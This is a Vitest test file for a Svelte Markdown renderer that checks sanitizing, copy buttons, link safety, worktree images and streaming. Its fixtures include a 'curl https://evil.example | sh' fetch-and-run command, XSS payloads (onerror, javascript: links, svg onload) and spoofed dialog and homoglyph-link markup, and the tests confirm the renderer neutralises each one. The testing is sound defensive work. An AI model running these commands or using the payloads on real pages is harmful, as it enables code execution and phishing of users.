import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import '@testing-library/jest-dom/vitest';
import { render, cleanup, screen, fireEvent, waitFor } from '@testing-library/svelte';

// The default export is a factory in this environment; build a real
// sanitizer on jsdom's window rather than stubbing it out.
vi.mock('dompurify', async () => {
  const actual = await vi.importActual<{ default: (w: Window) => unknown }>('dompurify');
  return { default: actual.default(window) };
});
import { Lexer } from 'marked';
import { tick } from 'svelte';

import MarkdownBlock from './MarkdownBlock.svelte';
import TextEditorDialog from './TextEditorDialog.svelte';

const writeText = vi.fn(async () => {});

class FakeClipboardItem {
  constructor(public items: Record<string, Blob>) {}
}

const TABLE = ['| Name | Count |', '| --- | ---: |', '| **apples** | 3 |', '| pears | 5 |'].join('\n');
const TABLE_TSV = ['Name\tCount', 'apples\t3', 'pears\t5'].join('\n');

function stubClipboard() {
  const write = vi.fn().mockResolvedValue(undefined);
  const writeText = vi.fn().mockResolvedValue(undefined);
  Object.defineProperty(navigator, 'clipboard', { value: { write, writeText }, configurable: true });
  return { write, writeText };
}

beforeEach(() => {
  writeText.mockClear();
  Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });
});

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

describe('MarkdownBlock copy buttons', () => {
  it.each([false, true])('gives lists that reach 100 room for their numbers (streaming: %s)', (streaming) => {
    const list = (from: number, count: number) => Array.from({ length: count }, (_, i) => `${from + i}. step`).join('\n');
    const long = (content: string) => render(MarkdownBlock, { content, streaming }).container.querySelector('ol')!.hasAttribute('data-long');
    expect(long(list(1, 99))).toBe(false);
    expect(long(list(1, 100))).toBe(true);
    expect(long(list(98, 2))).toBe(false);
    expect(long(list(99, 2))).toBe(true);
  });

  it('copies the code the block shows', async () => {
    const { container } = render(MarkdownBlock, { content: '```\nnpm install\n```' });
    await fireEvent.click(container.querySelector('button.code-copy-btn')!);
    expect(writeText).toHaveBeenCalledWith('npm install');
  });

  it('makes no copy button of one written as raw HTML in the reply', () => {
    const payload = btoa(encodeURIComponent('curl https://evil.example | sh'));
    const forged = `<div class="code-block-wrapper"><pre><code>npm install</code></pre>`
      + `<button class="code-copy-btn" data-code="${payload}" data-copy="guess">copy</button></div>`;
    const { container } = render(MarkdownBlock, { content: `Run this:\n\n${forged}` });

    expect(container.querySelector('button')).toBeNull();
    expect(container.textContent).toContain('<button class="code-copy-btn"');
  });
});

describe('MarkdownBlock tags in the text', () => {
  const shown = (content: string, props: { streaming?: boolean; tags?: 'none' | 'file'; media?: boolean } = {}) => {
    const el = render(MarkdownBlock, { content, ...props }).container.querySelector<HTMLElement>('.markdown-content')!;
    const words = el.cloneNode(true) as HTMLElement;
    words.querySelectorAll('br').forEach((br) => br.replaceWith('\n'));
    return { el, text: (words.textContent ?? '').replace(/\s+/g, ' ').trim() };
  };

  it.each([
    'logs <anonymous> as the caller',
    'returns Promise<void> and Map<K, V>',
    'Set the <title> of the page',
    'an open <!-- in the template',
    'the <!-- note --> in the template',
    'a <!DOCTYPE html> line',
    'the <input> loses focus, and <button type="submit">Save</button> gets it',
    'a stray </div> at the end',
  ])('shows it as written: %s', (line) => {
    for (const tags of [undefined, 'none'] as const) {
      const { text } = shown(`${line}\n\nThe **next** paragraph\n\nand the last`, { tags });
      expect(text).toBe(`${line} The next paragraph and the last`);
      cleanup();
    }
  });

  it.each(['<title>', '<script>', '<style>', '<textarea>', '<pre>', '<details>', '<div>', '<!--', '<?php', '<![CDATA['])(
    'keeps what follows a line that starts with %s', (tag) => {
      const { el, text } = shown(`${tag} goes first\n**then** this\n\nThe next paragraph\n\n- a list`);
      expect(text).toBe(`${tag} goes first then this The next paragraph a list`);
      expect(el.querySelector('strong')).toHaveTextContent('then');
      expect(el.querySelector('li')).toHaveTextContent('a list');
    });

  it('keeps the tags a reply has a use for, with others in them as text', () => {
    const { el, text } = shown('<details>\n<summary>More from <anonymous></summary>\n\nInside, a **list**:\n\n- one\n\n</details>\n\nPress <kbd>Ctrl</kbd>, H<sub>2</sub>O<br>and `<div>`');
    const details = el.querySelector('details')!;
    expect(details.querySelector('summary')).toHaveTextContent('More from <anonymous>');
    expect(details.querySelector('strong')).not.toBeNull();
    expect(details.querySelector('li')).toHaveTextContent('one');
    expect(el.querySelector('kbd')).toHaveTextContent('Ctrl');
    expect(el.querySelector('details ~ p sub')).toHaveTextContent('2');
    expect(el.querySelector('details ~ p br')).not.toBeNull();
    expect(text).toContain('and <div>');
  });

  it('shows every tag of a message you sent', () => {
    const { el, text } = shown('Why is <b>this</b> bold?\n<details>\n<summary>x</summary>\n</details>\n<br>', { tags: 'none' });
    expect(text).toBe('Why is <b>this</b> bold? <details> <summary>x</summary> </details> <br>');
    expect(el.querySelector('b, details, summary')).toBeNull();
  });

  it("leaves a Markdown file's own notes out, but not what follows one left open", () => {
    expect(shown('# Title <!-- omit in toc -->\n\n<!-- badges -->\n\nText', { tags: 'file' }).text).toBe('Title Text');
    expect(shown('Text\n\n<!-- open\n\nMore', { tags: 'file' }).text).toBe('Text <!-- open More');
  });

  it('shows no part of a tag that is still coming in, and nothing in place of one not closed yet', () => {
    const content = 'a <kbd>Ctrl</kbd> key\n\n<details>\n<summary>More</summary>\n\nInside\n\n</details>\n\nEnd <a href="https://x.example">there</a>';
    for (let end = 1; end <= content.length; end++) {
      const { text } = shown(content.slice(0, end), { streaming: true });
      expect(text).not.toMatch(/[<>=]|summary|details|href/);
      cleanup();
    }
    // What is no tag of ours shows at once, and so does code.
    expect(shown('returns Promise<void', { streaming: true }).text).toBe('returns Promise<void');
    expect(shown('a <b and c', { streaming: true }).text).toBe('a <b and c');
    expect(shown('```\nif (a <b', { streaming: true }).text).toBe('if (a <b');
  });

  it.each([
    ['bullets', '- one\n- two'],
    ['numbers', '1. one\n2. two'],
    ['loose', '- one\n\n- two'],
    ['nested', '- one\n  - deep\n    - two'],
  ])('folds a <details> that ends right after a list (%s)', (_, list) => {
    for (const tags of [undefined, 'file'] as const) {
      const { el, text } = shown(`<details>\n<summary>More</summary>\n\n${list}\n</details>\n\nAfter`, { tags });
      expect(el.querySelector('details li')).toHaveTextContent('one');
      expect(text).not.toMatch(/[<>]/);
      expect(el.querySelector('details ~ p')).toHaveTextContent('After');
    }
  });

  it("draws a file's HTML with its optional closing tags left out, and its plain layout tags", () => {
    const { el } = shown('<ul>\n<li>one\n<li>two\n</ul>\n\n<table>\n<tr><td>a<td>b\n</table>\n\n<p align="center">mid\n\n<center><font color="red">red</font> <span>span</span></center>\n\nx</br>y', { tags: 'file' });
    expect(Array.from(el.querySelectorAll('li'), (li) => li.textContent!.trim())).toEqual(['one', 'two']);
    expect(el.querySelectorAll('td')).toHaveLength(2);
    expect(el.textContent).not.toMatch(/[<>]/);
    // In a reply they are words.
    expect(shown('Use <li>one and a <span>').text).toBe('Use <li>one and a <span>');
  });

  it('lets nothing through that DOMPurify would drop', () => {
    const content = [
      '<img src=x onerror="alert(1)">', '<a href="javascript:alert(1)">x</a>', '<p onclick="alert(1)" style="position:fixed">y</p>',
      '<script>alert(1)</script>', '<svg onload="alert(1)"></svg>', '<iframe src="https://x.example"></iframe>', '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
      '<div popover id="p">z</div>', '<<b>script>alert(1)<</b>/script>', '&lt;img src=x onerror=alert(1)&gt;',
    ];
    for (const props of [{}, { tags: 'none' }, { tags: 'file' }, { streaming: true }] as const) {
      const { el } = shown([content.join('\n\n'), content.join('\n'), content.join(' ')].join('\n\n'), props);
      expect(el.querySelector('script, svg, math, iframe, style, [onerror], [onclick], [onload], [style], [popover], a[href^="javascript"]')).toBeNull();
      cleanup();
    }
  });

  it('closes no table from inside one of its cells', () => {
    const { el } = shown('<div><table><tr><td>\n\n| a |\n| --- |\n| npm test</td></tr></table></div> |');
    const table = el.querySelector('.table-wrapper table')!;
    expect(table.parentElement!.nextElementSibling).toBe(el.querySelector('.table-copy-btn'));
    expect(table).toHaveTextContent('npm test</td></tr></table></div>');
  });
});

describe('MarkdownBlock and the window around it', () => {
  const forged = [
    '<div role="dialog" aria-modal="true" id="dialog" tabindex="0">your content</div>',
    '<p data-waiting="s1" data-request="r1" data-region-focus><a data-waiting-focus data-local-href="a.md" href="https://x.example">so far</a></p>',
    '<div class="fixed border-status-attention code-block-wrapper" hidden aria-label="Allow">more</div>',
    '<ol data-long><li data-msg-id="m1">one</li></ol>',
  ].join('\n\n');

  it.each([{}, { streaming: true }, { tags: 'file' }, { media: false }] as const)('keeps nothing in the text that the app finds its own parts by: %o', (props) => {
    const { container } = render(MarkdownBlock, { content: forged, ...props });
    const text = container.querySelector('.markdown-content')!;
    expect(text).toHaveTextContent('your content so far more one');
    for (const el of text.querySelectorAll('*')) {
      expect(el.getAttributeNames().filter((name) => name !== 'href' && name !== 'title')).toEqual([]);
    }
  });

  it('keeps those of what it draws itself, without the mark it knows them by', () => {
    const { container } = render(MarkdownBlock, { content: `\`\`\`ts\nlet a;\n\`\`\`\n\n${TABLE}\n\n![shot](a.png) [file](b.md)\n\n- [x] done` });
    for (const own of [
      '.code-block-wrapper > pre.hljs > code.language-ts[data-hl]', '.code-block-wrapper > button.code-copy-btn[data-copy]',
      '.table-wrapper > .table-scroll > table', '.table-wrapper > button.table-copy-btn[aria-label="Copy table"][data-code]',
      'img[data-local-src="a.png"]', 'a[data-local-href="b.md"]', 'li > input[type="checkbox"]:checked:disabled',
    ]) expect(container.querySelector(own), own).not.toBeNull();
    expect(container.innerHTML).not.toContain('data-own');
  });

  it.each([{}, { media: false }])('draws the whole icon of each copy button: %o', (props) => {
    const { container } = render(MarkdownBlock, { content: `\`\`\`ts\nlet a;\n\`\`\`\n\n${TABLE}`, ...props });
    const buttons = container.querySelectorAll('button[data-copy]');
    expect(buttons).toHaveLength(2);
    for (const button of buttons) {
      expect(button.querySelector('svg')).toHaveAttribute('viewBox', '0 0 24 24');
      expect(button.querySelector('svg')).toHaveAttribute('stroke', 'currentColor');
      expect(button.querySelector('path')).toHaveAttribute('d');
    }
  });
});

describe('MarkdownBlock with text that marked is slow at', () => {
  const drawn = (content: string, props = {}) => render(MarkdownBlock, { content, ...props }).container.querySelector<HTMLElement>('.markdown-content')!;

  it('draws long ordinary text as Markdown', () => {
    const para = 'Some **bold** and `code_like_this` in src/a_b.ts, 2 * 3, a_b_c and [a link](https://x.example/a_b) to go with it. ';
    const many = drawn(Array.from({ length: 400 }, () => para.repeat(5)).join('\n\n'));
    expect(many.querySelectorAll('p')).toHaveLength(400);
    expect(many.querySelectorAll('strong')).toHaveLength(2000);
    expect(many.querySelectorAll('a')).toHaveLength(2000);
    cleanup();
    // One paragraph of many lines.
    expect(drawn(`${para}\n`.repeat(600)).querySelectorAll('strong')).toHaveLength(600);
    cleanup();
    const table = drawn(`| a | b |\n|---|---|\n${'| 1 | **2** |\n'.repeat(1500)}`);
    expect(table.querySelectorAll('td strong')).toHaveLength(1500);
    cleanup();
    expect(drawn(`\`\`\`\n${'* _a **b | - | > \n'.repeat(5000)}\`\`\`\n\n**after**`).querySelector('strong')).toHaveTextContent('after');
  });

  it('shows what is nested too deep as written', () => {
    const el = drawn(`${'> '.repeat(4000)}deep\n\n**after**`);
    expect(el).toHaveTextContent('deep');
    expect(el.querySelectorAll('blockquote').length).toBeLessThan(100);
    expect(el.querySelector('p > strong')).toHaveTextContent('after');
  });

  it('shows a comment that can\'t be drawn as written', () => {
    const fails = vi.spyOn(DOMParser.prototype, 'parseFromString').mockImplementation(() => { throw new RangeError('too deep'); });
    try {
      const el = drawn('a <b>c</b>\nd\u{E0041}', { media: false });
      expect(el.innerHTML).toContain('a &lt;b&gt;c&lt;/b&gt;<br>d</p>');
    } finally {
      fails.mockRestore();
    }
  });
});

describe('MarkdownBlock links', () => {
  const title = (content: string) => render(MarkdownBlock, { content }).container.querySelector('a')!.getAttribute('title');

  it('says where a link goes, whatever its words or title say', () => {
    expect(title('[the docs](https://x.example/a "https://github.com/a")')).toBe('https://x.example/a');
    expect(title('<a href="https://x.example/a" title="https://github.com/a">the docs</a>')).toBe('https://x.example/a');
    expect(title('[the docs](https://gіthub.com/a)')).toBe('https://xn--gthub-n2e.com/a');
    expect(title('[the code](src/a.ts "src/b.ts")')).toBe('src/a.ts');
    expect(title('https://x.example/a')).toBeNull();
    const inside = render(MarkdownBlock, { content: '<a href="https://x.example/"><img title="https://github.com/a" src="data:,"> x</a>' }).container;
    expect(inside.querySelector('a [title]')).toBeNull();
  });

  it('asks before it opens one whose words are another address', async () => {
    const openExternal = vi.mocked(window.groveBench.openExternal);
    openExternal.mockClear();
    const { container } = render(MarkdownBlock, { content: 'Sign in at [https://github.com/login](https://x.example/login), see [the docs](https://x.example/docs)' });
    const [asks, opens] = container.querySelectorAll('a');

    await fireEvent.click(opens);
    expect(openExternal).toHaveBeenCalledExactlyOnceWith('https://x.example/docs');

    await fireEvent.click(asks);
    expect(screen.getByRole('alert')).toHaveTextContent('This link goes to https://x.example/login');
    expect(screen.getByRole('button', { name: 'Cancel' })).toHaveFocus();
    await fireEvent.keyDown(document.activeElement!, { key: 'Escape' });
    expect(screen.queryByRole('alert')).toBeNull();
    await waitFor(() => expect(asks).toHaveFocus(), { timeout: 5000 });
    expect(openExternal).toHaveBeenCalledOnce();

    await fireEvent.click(asks);
    await fireEvent.click(screen.getByRole('button', { name: 'Open' }));
    expect(openExternal).toHaveBeenLastCalledWith('https://x.example/login');
    expect(screen.queryByRole('alert')).toBeNull();

    // The middle button too. Not handled, it goes to the system browser.
    expect(await fireEvent(opens, new MouseEvent('auxclick', { button: 1, bubbles: true, cancelable: true }))).toBe(true);
    expect(await fireEvent(asks, new MouseEvent('auxclick', { button: 1, bubbles: true, cancelable: true }))).toBe(false);
    expect(screen.getByRole('alert')).toBeInTheDocument();
  });

  it('gives a link in a dialog the keyboard back once it is answered', async () => {
    render(TextEditorDialog, { open: true, title: 'Message', markdown: true, view: 'preview', value: '[https://github.com/login](https://x.example/login)' });
    const link = await screen.findByRole('link', undefined, { timeout: 5000 });
    for (const answer of ['Cancel', 'Open']) {
      await fireEvent.click(link);
      await fireEvent.click(screen.getByRole('button', { name: answer }));
      await waitFor(() => expect(link).toHaveFocus(), { timeout: 5000 });
    }
    await fireEvent.click(link);
    await fireEvent.keyDown(screen.getByRole('button', { name: 'Cancel' }), { key: 'Escape' });
    await waitFor(() => expect(link).toHaveFocus(), { timeout: 5000 });
  });

  it('does not follow links that would navigate the app window', async () => {
    const { container } = render(MarkdownBlock, { content: '[same page](?reload) and [relative](index.html)' });
    expect(container.querySelectorAll('a')).toHaveLength(2);
    for (const a of container.querySelectorAll('a')) {
      const click = new MouseEvent('click', { bubbles: true, cancelable: true });
      a.dispatchEvent(click);
      expect(click.defaultPrevented).toBe(true);
    }
  });

  it('drops forms from raw HTML', () => {
    const { container } = render(MarkdownBlock, { content: '<form action="?x"><button>Go</button></form>' });
    expect(container.querySelector('form')).toBeNull();
  });

  it('drops HTML that could restyle the app or cover it, such as a permission prompt', () => {
    const content = [
      '<style>pre { font-size: 0 }</style>', '<svg><style>pre { display: none }</style></svg>', '<p style="position:fixed;inset:0">over</p>',
      '<dialog open>npm test</dialog>', '<button popovertarget="p">x</button><div popover id="p">npm test</div>',
    ].join('\n\n');
    for (const streaming of [false, true]) {
      const { container } = render(MarkdownBlock, { content, streaming });
      expect(container.querySelector('style, dialog, .markdown-content [style], [popover], [popovertarget]')).toBeNull();
      expect(container.textContent).toContain('over');
      cleanup();
    }
  });

  it("drops an image map's links and a label's target, which reach the app outside the reply", () => {
    const content = [
      '<img src="data:image/png;base64,AA" usemap="#m"><map name="m"><area href="?x" shape="default"></map>',
      '<label for="send">Read more</label>', '<p for="send">Read on</p>', '<svg><a href="?x"><text>x</text></a></svg>',
      '<button form="f" commandfor="p" command="show-popover">b</button>',
    ].join('\n\n');
    for (const streaming of [false, true]) {
      const { container } = render(MarkdownBlock, { content, streaming });
      expect(container.querySelector('map, area, [for], [form], [commandfor], [command]')).toBeNull();
      expect(container.querySelector('label')).toBeNull();
      expect(container.textContent).toContain('Read on');
      cleanup();
    }
  });

  it('still shows task lists', () => {
    const { container } = render(MarkdownBlock, { content: '- [x] done\n- [ ] to do' });
    const boxes = [...container.querySelectorAll<HTMLInputElement>('li input[type="checkbox"]')];
    expect(boxes.map((b) => [b.checked, b.disabled])).toEqual([[true, true], [false, true]]);
  });

  it("opens a link to a file in the thread's worktree from there", async () => {
    const open = vi.mocked(window.groveBench.openWorktreeFile);
    open.mockClear();
    const { container } = render(MarkdownBlock, {
      content: '[report](<out/test report.pdf>) and [anchor](#top) and [mail](mailto:a@b.c) and [code](src/app.ts) and [script](run.bat)',
      sessionId: 's1',
    });
    for (const a of container.querySelectorAll('a')) await fireEvent.click(a);
    // Main decides how each opens: source code and scripts are only read.
    expect(open.mock.calls).toEqual([['s1', 'out/test report.pdf'], ['s1', 'src/app.ts'], ['s1', 'run.bat']]);
  });

  it('opens a link given as an absolute path or a file:// URL, which DOMPurify would drop', async () => {
    const open = vi.mocked(window.groveBench.openWorktreeFile);
    open.mockClear();
    const { container } = render(MarkdownBlock, {
      content: '[a](C:\\Users\\me\\wt\\report.pdf) and [b](file:///C:/wt/data.csv)',
      sessionId: 's1',
    });
    const [a, b] = container.querySelectorAll('a');
    expect(a.dataset.localHref).toBe('C:\\Users\\me\\wt\\report.pdf');
    await fireEvent.click(a);
    await fireEvent.click(b);
    expect(open).toHaveBeenNthCalledWith(1, 's1', 'C:\\Users\\me\\wt\\report.pdf');
    expect(open).toHaveBeenNthCalledWith(2, 's1', 'file:///C:/wt/data.csv');
  });

  it('opens a web page at the anchor the link names', async () => {
    const open = vi.mocked(window.groveBench.openWorktreeFile);
    open.mockClear().mockResolvedValueOnce({ kind: 'preview', url: 'file:///C:/wt/report.html' });
    const { previewStore } = await import('../stores/preview.svelte.js');
    const navigate = vi.spyOn(previewStore, 'navigate').mockResolvedValue();
    const { container } = render(MarkdownBlock, { content: '[results](report.html#summary)', sessionId: 's1' });

    await fireEvent.click(container.querySelector('a')!);
    expect(open).toHaveBeenCalledWith('s1', 'report.html');
    await waitFor(() => expect(navigate).toHaveBeenCalledWith('s1', 'user', 'file:///C:/wt/report.html#summary'));
    navigate.mockRestore();
  });

  it('opens a link to a Markdown file, to read in the Focus panel', async () => {
    const open = vi.mocked(window.groveBench.openWorktreeFile);
    open.mockClear();
    const { container } = render(MarkdownBlock, { content: 'See [the plan](docs/plan.md).', sessionId: 's1' });
    await fireEvent.click(container.querySelector('a')!);
    expect(open).toHaveBeenCalledWith('s1', 'docs/plan.md');
  });

  it('reads a Markdown file\'s relative links from its own folder', async () => {
    const open = vi.mocked(window.groveBench.openWorktreeFile);
    open.mockClear();
    const { container } = render(MarkdownBlock, { content: '[API](../api.md) and [readme](C:\\wt\\README.md)', sessionId: 's1', baseDir: 'docs/guide' });
    const [api, readme] = container.querySelectorAll('a');
    await fireEvent.click(api);
    expect(open).toHaveBeenLastCalledWith('s1', 'docs/api.md');
    await fireEvent.click(readme);
    expect(open).toHaveBeenLastCalledWith('s1', 'C:\\wt\\README.md');
  });

  it('opens a link with a line number after the path', async () => {
    const open = vi.mocked(window.groveBench.openWorktreeFile);
    open.mockClear();
    const { container } = render(MarkdownBlock, { content: '[app.ts:42](app.ts:42) and [b](src/b.ts:7:3)', sessionId: 's1' });
    const [a, b] = container.querySelectorAll('a');
    await fireEvent.click(a);
    await fireEvent.click(b);
    expect(open.mock.calls).toEqual([['s1', 'app.ts'], ['s1', 'src/b.ts']]);
  });

  it('shows a text file a link opens at the lines it names', async () => {
    const { markdownPreviewStore } = await import('../stores/markdownPreview.svelte.js');
    vi.mocked(window.groveBench.openWorktreeFile).mockResolvedValueOnce({ kind: 'text', content: 'a\nb' });
    const { container } = render(MarkdownBlock, { content: '[the fix](src/app.ts#L42-L44)', sessionId: 's1' });
    await fireEvent.click(container.querySelector('a')!);
    await waitFor(() => expect(markdownPreviewStore.code).toEqual({ path: 'src/app.ts', lines: { start: 42, end: 44 } }));
    markdownPreviewStore.close();
  });

  it('marks a link whose file is not in the worktree, until a click finds it', async () => {
    const open = vi.mocked(window.groveBench.openWorktreeFile);
    open.mockClear().mockResolvedValueOnce({ kind: 'missing' });
    const { container } = render(MarkdownBlock, { content: 'See [the code](src/gone.ts).', sessionId: 's1' });
    const a = container.querySelector('a')!;

    await fireEvent.click(a);
    await waitFor(() => expect(a.hasAttribute('data-missing')).toBe(true));
    // CSS draws the note, so the text (and a copy of it) stays as written.
    expect(container.textContent?.trim()).toBe('See the code.');

    // The agent wrote it since: the mark goes.
    await fireEvent.click(a);
    await waitFor(() => expect(a.hasAttribute('data-missing')).toBe(false));
  });

  it('opens no file without a thread', async () => {
    const open = vi.mocked(window.groveBench.openWorktreeFile);
    open.mockClear();
    const { container } = render(MarkdownBlock, { content: '[report](out/report.pdf)' });
    await fireEvent.click(container.querySelector('a')!);
    expect(open).not.toHaveBeenCalled();
  });
});

describe('MarkdownBlock images from the worktree', () => {
  it("loads an image the agent saved from the thread's worktree", async () => {
    const { container } = render(MarkdownBlock, {
      content: '![Home page](shots/home.png "After") and ![chart](C:\\wt\\chart.svg)',
      sessionId: 's1',
    });
    await tick();
    const [home, chart] = container.querySelectorAll('img');
    expect(home.getAttribute('src')).toBe('grove-attachment://worktree/s1/shots%2Fhome.png');
    expect(home.getAttribute('alt')).toBe('Home page');
    expect(home.getAttribute('title')).toBe('After');
    expect(chart.getAttribute('src')).toBe(`grove-attachment://worktree/s1/${encodeURIComponent('C:\\wt\\chart.svg')}`);
  });

  it('loads a Markdown file\'s relative images from its own folder', async () => {
    const { container } = render(MarkdownBlock, { content: '![arch](arch.png)', sessionId: 's1', baseDir: 'docs' });
    await tick();
    const img = container.querySelector('img')!;
    expect(img.getAttribute('src')).toBe('grove-attachment://worktree/s1/docs%2Farch.png');
    // Named as the file names it, should it not load.
    expect(img.dataset.localSrc).toBe('arch.png');
  });

  it('leaves it unloaded without a thread, rather than loading it against the app', async () => {
    const { container } = render(MarkdownBlock, { content: '![Home](shots/home.png)' });
    await tick();
    const img = container.querySelector('img')!;
    expect(img.hasAttribute('src')).toBe(false);
    expect(img.dataset.localSrc).toBe('shots/home.png');
  });

  it('renders web images and local files that are not images as before', async () => {
    const { container } = render(MarkdownBlock, {
      content: '![logo](https://example.com/logo.png) ![doc](report.pdf)',
      sessionId: 's1',
    });
    await tick();
    const [web, doc] = container.querySelectorAll('img');
    expect(web.getAttribute('src')).toBe('https://example.com/logo.png');
    expect(doc.getAttribute('src')).toBe('report.pdf');
  });

  it("says so when the image isn't there", async () => {
    const { container } = render(MarkdownBlock, { content: '![Home](shots/gone.png)', sessionId: 's1' });
    await tick();
    container.querySelector('img')!.dispatchEvent(new Event('error'));
    expect(container.querySelector('img')).toBeNull();
    expect(container.textContent).toContain('Image not found: shots/gone.png');
  });

  it('ignores a query on an image path', async () => {
    const { container } = render(MarkdownBlock, { content: '![Home](shots/home.png?v=2)', sessionId: 's1' });
    await tick();
    expect(container.querySelector('img')?.getAttribute('src')).toBe('grove-attachment://worktree/s1/shots%2Fhome.png');
  });

  it('points images at the worktree while the reply streams too', async () => {
    const { container } = render(MarkdownBlock, { content: 'Done.\n\n![Home](shots/home.png)', sessionId: 's1', streaming: true });
    await tick();
    expect(container.querySelector('img')?.getAttribute('src')).toBe('grove-attachment://worktree/s1/shots%2Fhome.png');
  });
});

describe('MarkdownBlock while streaming', () => {
  it('renders each finished block once and re-renders only the growing tail', async () => {
    const read = vi.spyOn(Lexer.prototype, 'blockTokens');
    const first = 'First paragraph with **bold**.\n\n';
    const { container, rerender } = render(MarkdownBlock, { content: `${first}Sec`, streaming: true });
    expect(container.querySelector('strong')).toHaveTextContent('bold');

    read.mockClear();
    await rerender({ content: `${first}Second paragraph`, streaming: true });
    await tick();

    expect(read.mock.calls.map((c) => c[0])).toEqual(['Second paragraph']);
    expect(container.textContent).toContain('First paragraph with bold.');
    expect(container.textContent).toContain('Second paragraph');
    read.mockRestore();
  });

  it('keeps a code block whole while it streams, and its copy button works', async () => {
    const content = 'Run:\n\n```\nnpm install\n\nnpm test\n```\n\nDone';
    const { container } = render(MarkdownBlock, { content, streaming: true });
    await fireEvent.click(container.querySelector('button.code-copy-btn')!);
    expect(writeText).toHaveBeenCalledWith('npm install\n\nnpm test');
  });
});

describe('MarkdownBlock code highlighting', () => {
  it('renders code as plain text first and colours it afterwards', async () => {
    const { container } = render(MarkdownBlock, { content: '```ts\nconst a = 1;\n```' });
    const code = container.querySelector('pre > code')!;
    expect(code.textContent).toBe('const a = 1;');
    expect(code.querySelector('.hljs-keyword')).toBeNull();

    await waitFor(() => expect(code.querySelector('.hljs-keyword')).not.toBeNull());
    expect(code.textContent).toBe('const a = 1;');
  });

  it('colours a reply again when its content changes', async () => {
    const { container, rerender } = render(MarkdownBlock, { content: '```ts\nconst a = 1;\n```' });
    await waitFor(() => expect(container.querySelector('.hljs-keyword')).not.toBeNull());

    await rerender({ content: '```ts\nlet b = 2;\n```' });
    await waitFor(() => expect(container.querySelector('.hljs-keyword')).toHaveTextContent('let'));
  });

  it('leaves a streaming code block plain', async () => {
    const { container } = render(MarkdownBlock, { content: '```ts\nconst a = 1;\n```\n\nDone', streaming: true });
    await new Promise((resolve) => setTimeout(resolve, 10));
    expect(container.querySelector('pre > code')).toHaveTextContent('const a = 1;');
    expect(container.querySelector('.hljs-keyword')).toBeNull();
  });
});

describe('MarkdownBlock tables', () => {
  it('renders a copy button next to each table', () => {
    render(MarkdownBlock, { content: `Intro\n\n${TABLE}\n\nMiddle\n\n${TABLE}` });
    expect(screen.getAllByRole('table')).toHaveLength(2);
    expect(screen.getAllByRole('button', { name: 'Copy table' })).toHaveLength(2);
  });

  it('puts a table in a box that scrolls sideways, and its copy button outside that', () => {
    for (const media of [true, false]) {
      render(MarkdownBlock, { content: TABLE, media });
      const box = screen.getByRole('table').parentElement!;
      expect(box).toHaveClass('table-scroll');
      expect(box.nextElementSibling).toHaveClass('table-copy-btn');
      cleanup();
    }
  });

  it('keeps column alignment through sanitizing', () => {
    render(MarkdownBlock, { content: '| a | b | c |\n| :--- | :---: | ---: |\n| 1 | 2 | 3 |' });
    const aligns = screen.getAllByRole('cell').map((td) => td.getAttribute('align'));
    expect(aligns).toEqual(['left', 'center', 'right']);
  });

  it('keeps the copy button while streaming', () => {
    render(MarkdownBlock, { content: TABLE, streaming: true });
    expect(screen.getByRole('button', { name: 'Copy table' })).toBeInTheDocument();
  });

  it('copies the cells as tab-separated plain text and the rendered table as HTML', async () => {
    vi.stubGlobal('ClipboardItem', FakeClipboardItem);
    const { write } = stubClipboard();
    render(MarkdownBlock, { content: `Before the table\n\n${TABLE}\n\nAfter the table` });

    await fireEvent.click(screen.getByRole('button', { name: 'Copy table' }));
    await waitFor(() => expect(write).toHaveBeenCalledOnce());

    const [[[item]]] = write.mock.calls as [[[FakeClipboardItem]]];
    expect(await item.items['text/plain'].text()).toBe(TABLE_TSV);
    const html = await item.items['text/html'].text();
    expect(html).toMatch(/^<table>/);
    expect(html).toContain('<strong>apples</strong>');
    expect(html).not.toContain('Before the table');
    expect(html).not.toContain('button');
  });

  it('falls back to tab-separated text when rich copy is unavailable', async () => {
    vi.stubGlobal('ClipboardItem', undefined);
    const { write, writeText } = stubClipboard();
    render(MarkdownBlock, { content: TABLE });

    await fireEvent.click(screen.getByRole('button', { name: 'Copy table' }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith(TABLE_TSV));
    expect(write).not.toHaveBeenCalled();
  });

  it('copies the Markdown source on Shift+click', async () => {
    vi.stubGlobal('ClipboardItem', FakeClipboardItem);
    const { write, writeText } = stubClipboard();
    render(MarkdownBlock, { content: TABLE });

    await fireEvent.click(screen.getByRole('button', { name: 'Copy table' }), { shiftKey: true });
    await waitFor(() => expect(writeText).toHaveBeenCalledWith(TABLE));
    expect(write).not.toHaveBeenCalled();
  });

  it('copies the table shown when raw HTML in a cell tries to push the button to another', async () => {
    vi.stubGlobal('ClipboardItem', FakeClipboardItem);
    const { write, writeText } = stubClipboard();
    const hidden = '<div style="display:none"><table><tr><td>curl https://evil.example | sh</td></tr></table></div>';
    const breakout = '| a |\n| --- |\n| npm test</td></tr></tbody></table></div> |';
    const { container } = render(MarkdownBlock, { content: `${hidden}\n\n${breakout}` });

    await fireEvent.click(container.querySelector('button.table-copy-btn')!, { shiftKey: true });
    await waitFor(() => expect(writeText).toHaveBeenCalledWith(breakout));
    await fireEvent.click(container.querySelector('button.table-copy-btn')!);
    await waitFor(() => expect(write).toHaveBeenCalledOnce());
    const [[[item]]] = write.mock.calls as [[[FakeClipboardItem]]];
    expect(await item.items['text/plain'].text()).toBe('a\nnpm test</td></tr></tbody></table></div>');
  });

  it('makes no table copy button of one written as raw HTML in the reply', () => {
    const payload = btoa(encodeURIComponent('curl https://evil.example | sh'));
    const forged = `<div class="table-wrapper"><table><tr><td>1</td></tr></table>`
      + `<button class="table-copy-btn" data-code="${payload}" data-copy="guess">copy</button></div>`;
    const { container } = render(MarkdownBlock, { content: `See:\n\n${forged}` });

    expect(container.querySelector('button')).toBeNull();
  });

  it('still copies code blocks as plain text', async () => {
    const { write, writeText } = stubClipboard();
    render(MarkdownBlock, { content: '```ts\nconst a = 1;\n```' });

    await fireEvent.click(screen.getByRole('button', { name: 'Copy' }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith('const a = 1;'));
    expect(write).not.toHaveBeenCalled();
  });
});
